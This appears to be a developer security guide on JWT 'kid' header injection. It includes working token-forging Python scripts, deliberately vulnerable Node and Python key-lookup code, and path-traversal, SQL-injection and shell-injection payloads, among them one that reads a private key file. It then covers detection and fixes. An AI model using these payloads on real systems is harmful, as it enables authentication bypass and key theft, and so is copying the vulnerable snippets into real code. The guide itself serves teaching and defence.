---
title: JWT "kid" Header Parameter Injection
description: A developer guide to the JWT kid header parameter injection flaw — how attacker-controlled key IDs enable path traversal, SQL injection, command injection, and algorithm confusion to forge valid tokens, plus detection and mitigation.
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# JWT "kid" Header Parameter Injection

A JSON Web Token (JWT) is a base64url-encoded, signed container with three parts: a **header**, a **payload**, and a **signature**. The header carries metadata about the token — most importantly the signing algorithm (`alg`) and, optionally, a **Key ID** (`kid`). The `kid` parameter is meant to tell the verifier *which* key from a set of keys should be used to check the signature.

The `kid` field only works because the server **trusts it as a lookup hint**. When an application passes an attacker-controlled `kid` directly into a filesystem path, a SQL query, or a shell command to fetch the verification key, the attacker can steer the server into using key material of the attacker's choosing — and then forge tokens that pass verification.

This page explains the vulnerability, walks through real exploit code, and gives concrete fixes.

---

## At a Glance

| Attribute | Detail |
|---|---|
| **Root cause** | Unvalidated `kid` header value used to resolve or fetch the verification key |
| **Impact** | Full authentication bypass, privilege escalation, key disclosure, remote code execution (via command injection) |
| **Primary CWEs** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) Improper Verification of Cryptographic Signature, [CWE-73](https://cwe.mitre.org/data/definitions/73.html) Path Traversal, [CWE-89](https://cwe.mitre.org/data/definitions/89.html) SQL Injection, [CWE-78](https://cwe.mitre.org/data/definitions/78.html) OS Command Injection |
| **Severity** | High to Critical |
| **Where the bug lives** | Application glue code that resolves keys — the JWT library itself usually does not resolve `kid` for you |
| **First widely documented** | Around 2015–2016 together with `alg` confusion research (e.g., Tim McLean's "Critical vulnerabilities in JSON Web Token libraries") |

---

## What `kid` Is and Why It Is Dangerous

In [RFC 7515 (§4.1.4)](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4), `kid` is a "hint" that identifies which key was used to protect the JWS. A typical header looks like:

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

The token is transmitted as three dot-separated base64url segments:

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

Two facts make this interesting for attackers:

1. **The header is signed by nobody.** The header is read *before* signature verification, so the attacker can set `kid` to any string — path separators, spaces, single quotes, shell metacharacters. Base64url encoding does not restrict the decoded JSON content at all.
2. **The server acts on `kid` before it knows whether the token is legitimate.** The key lookup happens first; verification happens second.

The bug is not in JWT libraries. Libraries like `jsonwebtoken` (Node.js), `PyJWT`, and `jjwt` expect *you* to supply the correct key. The vulnerability appears in the code that maps `kid` to a key.

---

## Why It Matters

- **Complete authentication bypass.** An attacker presents a self-signed token that the server accepts as a valid session for `admin`, `root`, or any other identity.
- **No user interaction required.** The attack is entirely offline once the attacker knows (or can guess) how keys are resolved.
- **Key material disclosure.** Path traversal and command injection can read private keys (`/etc/ssl/private/...`, application secrets) from the server.
- **Chained with `alg` confusion.** Even a server that uses asymmetric RSA keys can be downgraded to symmetric HMAC, with the *public* key used as the HMAC secret.
- **Silent in logs.** Verification failures and successes look identical to normal traffic; there is no second factor or anomaly unless you add one.

---

## Attack Anatomy

The attack always follows the same shape:

```
 Attacker
   │
   │ 1. Forge JWT: set a malicious kid and an HS256 (or downgraded) alg,
   │    then sign with the key material the server will derive.
   ▼
┌───────────────────────────────┐
│ Header                        │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← path traversal
│ }                             │
└───────────────────────────────┘
   │
   │ 2. Server resolves verification key using kid
   ▼
┌───────────────────────────────┐
│ Key resolution                │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → reads /dev/null (empty)   │
└───────────────────────────────┘
   │
   │ 3. Signature checked with derived key
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Token accepted → authenticated as admin
   ▼
 Authentication bypass
```

Concretely, the steps an attacker performs:

1. Obtain *any* token from the target (or just decode the public JWT format — the header format is documented).
2. Craft a new header with a malicious `kid` and, usually, `"alg": "HS256"`.
3. Sign the token with the secret the server will derive:
   - empty string when `kid` points to `/dev/null`,
   - the bytes of a public key file when exploiting `alg` confusion,
   - an attacker-chosen string when `kid` injects a `UNION SELECT` into SQL,
   - the output of a shell command when the server executes `kid`.
4. Send the token. The server resolves the key using the malicious `kid`, verifies the signature against that derived key, and accepts the token.

---

## Attack Variants

### 1. Path Traversal → Empty-Key Forgery (`/dev/null`)

The most famous variant. The server builds a filesystem path from `kid`:

```javascript
// VULNERABLE: kid is concatenated into a filesystem path.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

An attacker sends:

```
kid = "../../../../../../dev/null"
```

The server resolves `/opt/app/keys/../../../../../../dev/null` → `/dev/null`, reads an **empty file**, and uses an **empty HMAC secret** to verify the signature. Signing with an empty key is trivial:

```python
#!/usr/bin/env python3
"""Forge a JWT for the /dev/null empty-key attack."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null is empty; HMAC with an empty key
    )
    print(token)
```

Notes:

- `path.join()` / `path.resolve()` **do not** save you when the base path is absolute. Normalization collapses `..` segments up to the filesystem root, so `path.join('/opt/app/keys', '../../../../dev/null')` still reaches `/dev/null`. Only an explicit containment check fixes this.
- Any *known* file content can be used the same way, not just an empty file. If the attacker can predict or obtain file bytes, those bytes become the HMAC secret. PEM files are a common target because they are public.

### 2. SQL Injection → Attacker-Chosen Secret

Some applications store key material in a database and look it up by `kid`:

```python
# VULNERABLE: kid is interpolated into a SQL statement.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

An attacker sends:

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

The server executes:

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

The query returns the attacker's literal as the key material, and the attacker signs with it:

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # returned by the injected UNION SELECT
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

Notes:

- The exact quoting and comment syntax vary by database (`-- ` works in SQLite, PostgreSQL, MySQL; `/*` also works in MySQL). Test against the target's dialect.
- The fix is the same as for any SQL injection: parameterized queries, never string interpolation.

### 3. Command Injection → RCE / Arbitrary File Read

If the server shells out to fetch a key file:

```javascript
// VULNERABLE: kid is interpolated into a shell command.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

An attacker can break out of the path and run arbitrary commands:

```
kid = "; whoami #"
```

The server executes:

```sh
cat /opt/app/keys/; whoami #
```

`cat` fails on the bogus path, `whoami` prints, and the attacker gets a command-execution primitive. Better, an attacker can read the server's private key material:

```
kid = "; cat /etc/ssl/private/keys.db #"
```

Notes:

- Command injection here is usually demonstrated for **remote code execution** or **file disclosure**; it is a stronger primitive than signature forgery alone.
- Shell metacharacters survive base64url encoding, so `;`, `$`, `` ` ``, `&`, `|`, and `#` arrive intact in the decoded header.

### 4. Algorithm Confusion (`kid` + `alg`)

The `kid` attack often pairs with the classic **algorithm confusion** weakness: the server normally verifies with an RSA public key, but the verification call mistakenly allows `HS256`. The attacker sets `kid` to the name of a *public* key file and signs with the public key *bytes* as an HMAC secret.

```javascript
// VULNERABLE: asymmetric key file loaded into a symmetric algorithm.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Public key file selected by kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...and HS256 is allowed alongside RS256 — the confusion.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

Attack:

```python
import jwt

# RSA public keys are, by design, public. The attacker can read them.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # public key bytes used as an HMAC secret
    algorithm="HS256",
    headers={"kid": "public"},  # resolves to public.pem on the server
)
```

The server loads `public.pem`, interprets its PEM bytes as an HMAC secret, and — because `HS256` is in the allowed algorithm list — verifies the attacker's token. This exact class of bug was documented in 2015 by Tim McLean and found in multiple popular JWT libraries.

---

## A Complete Vulnerable Server (Path Traversal)

To reproduce the attack locally, this is the minimal broken verifier:

```javascript
// server.js — DO NOT USE. Deliberately vulnerable JWT verifier.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid is concatenated into a filesystem path.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

Exploit it:

```bash
# 1. Start the server with a keys/ directory containing some key file.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Capture any existing token (or craft a dummy one), then tamper:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Present the forged token:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

If `keys/` lives next to the server, the path `keys/../../../../../../dev/null` climbs out of the project directory and lands on `/dev/null`. The server reads zero bytes, and the empty-string HMAC signature matches.

---

## Detecting and Testing

### Manual Testing

1. Decode a token and inspect the header: does the server echo or accept an arbitrary `kid`?
2. Send a token with each of these `kid` values and observe behavior:
   - `../../../../../../etc/passwd` — path traversal (watch for timing, errors, or a change in verification result),
   - `' UNION SELECT 'pwned' -- ` — SQL injection (sign with `pwned`),
   - `; sleep 5 #` — command injection (watch for a 5-second delay),
   - a known public key filename combined with `alg: HS256` — algorithm confusion.
3. A 200 response with attacker-chosen claims is a confirmed bypass.

### Tooling

**jwt_tool** — Ecosystem: Python 3.x / CLI. It automates header tampering and re-signing:

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

Other options: Burp Suite's **JWT Editor** extension and the PortSwigger **JWT authentication bypass via `kid` header path traversal** lab in the Web Security Academy.

### Static Analysis

Search the codebase for `kid` flowing into dangerous sinks:

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

Any hit where `kid` is concatenated into a path, a SQL string, or a shell command is a finding. Note that `path.join` and `path.resolve` are *not* automatically safe when the base path is absolute.

---

## Fixes and Mitigations

### 1. Registry / Allowlist (Preferred)

Never resolve keys dynamically from attacker input. Maintain an explicit map of `kid` → key object, where `kid` is an opaque server-chosen identifier:

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// The ONLY place keys are resolved from.
// kid values are opaque strings chosen by the server, not by the client.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

The map is the contract: unknown `kid` → reject. No filesystem, SQL, or shell is ever involved.

### 2. Parameterized Queries (If a Database Is Unavoidable)

If you genuinely must store key material in a database, at minimum use parameterized queries:

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SAFE: kid is bound as data, never parsed as SQL syntax.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

Parameterization fixes the injection, but it does **not** fix the trust problem: an attacker can still enumerate valid IDs. Pair it with the registry pattern — store only server-issued opaque IDs and treat any unknown ID as an error.

### 3. Input Validation as Defense in Depth

Validate `kid` *before* any lookup, even with an allowlist:

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...lookup in registry / parameterized query...
```

Format validation alone is not a complete fix (a valid-format UUID can still name a sensitive row), but it kills the path-traversal and command-injection variants outright and is cheap to add.

### 4. Pin Algorithms

- Store the expected algorithm alongside each key and reject mismatches (see the registry example above).
- Never include `HS256` in the allowed list for an asymmetric-keyed verifier. The `algorithms` array is a security control, not a convenience feature.
- Reject ambiguity: if a key entry says `RS256`, a token claiming `alg: HS256` for that `kid` must fail.

### 5. Safer Key Distribution (JWKS)

If you need key rotation without redeploys, serve keys from a JWKS endpoint and fetch them with a hardened client:

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // hardcoded, trusted
});

function getKey(header, callback) {
  // client does NOT accept an arbitrary URL from the token header.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

Hardcode the `jwksUri`; never trust the `jku` header; use TLS; and pin `algorithms: ['RS256']` (or your intended asymmetric set).

### 6. Verify the Full Claim Set

Key handling is only half of JWT security. Always validate `exp`, `nbf`, `iss`, and `aud` after signature verification, and use the library's built-in validation rather than hand-rolling checks.

---

## Trade-offs

| Approach | Security | Operational cost | Notes |
|---|---|---|---|
| Static registry / allowlist | Best | Low | Manual step on key rotation; the `kid` set is versioned with the app |
| DB-backed lookup (parameterized) | Good | Medium | Adds a database dependency to the auth path; still needs opaque, server-issued IDs |
| Format validation only | Weak by itself | Low | Stops path/command variants; does not stop SQLi or ID enumeration |
| JWKS endpoint | Medium–Good | Medium–High | Enables rotation without redeploys; watch `jku`/SSRF surface, caching, and algorithm pinning |
| Shared-secret HMAC (HS*) | Poor for multi-party | Low | Every holder of the secret can mint tokens; prefer asymmetric algorithms |

The registry approach costs a deploy-config change on rotation. The pragmatic compromise for most systems: **an allowlist of `kid` values** stored in config, each mapped to a key reference — so `kid` never touches a filesystem path, SQL statement, or shell command.

---

## Best Practices Checklist

- [ ] Treat the **entire JWT header** as untrusted input — including `kid`, `jku`, `jwk`, `x5u`, `x5c`.
- [ ] Never concatenate `kid` into a filesystem path, SQL string, shell command, or URL.
- [ ] Resolve keys only from a server-side registry keyed by opaque, server-issued IDs.
- [ ] Reject unknown `kid` values instead of falling back to a default key.
- [ ] Validate `kid` format (e.g., UUID or `^[A-Za-z0-9-]{1,64}$`) as defense in depth.
- [ ] Pin the algorithm per key; never allow symmetric algorithms for asymmetric keys.
- [ ] Validate `exp`, `nbf`, `iss`, and `aud` after signature verification.
- [ ] Use asymmetric algorithms (`RS256`, `ES256`, `EdDSA`) for anything multi-party; keep HMAC secrets high-entropy and rotated if HS* is truly required.
- [ ] Add monitoring for repeated verification failures and unexpected `kid` values.

---

## Related Header-Parameter Attacks

`kid` is not the only header parameter that can be weaponized:

| Header | Attack | Notes |
|---|---|---|
| `kid` | Path traversal, SQLi, command injection, algorithm confusion | Covered on this page |
| `jku` | SSRF / fetching attacker-hosted JWKS | Validate URL against an allowlist; never fetch arbitrary URLs |
| `jwk` | Embedded attacker key | Reject in-token keys unless the application genuinely requires them |
| `x5u` / `x5c` | Attacker-supplied X.509 chain / SSRF | Pin CAs and validate the certificate chain against a trusted root |
| `alg` | Algorithm confusion / `none` | Always pass an explicit `algorithms` allowlist |

---

## References

- RFC 7515 — JSON Web Signature (JWS): [`kid` definition](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean, [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy, [JWT attacks](https://portswigger.net/web-security/jwt) — includes the `kid` path-traversal lab
- ticarpi, [jwt_tool](https://github.com/ticarpi/jwt_tool) — JWT testing toolkit

---

## Summary

JWT `kid` header parameter injection is a high-severity authentication flaw caused by code that treats an attacker-controlled header field as a trusted key-selection primitive. Whatever it feeds — a filesystem path, a SQL WHERE clause, a shell command, or an algorithm decision — becomes a forgery primitive. The fix is simple to state and cheap to implement: **keep `kid` out of paths, statements, and commands entirely, and resolve keys only from a server-side registry with pinned algorithms.**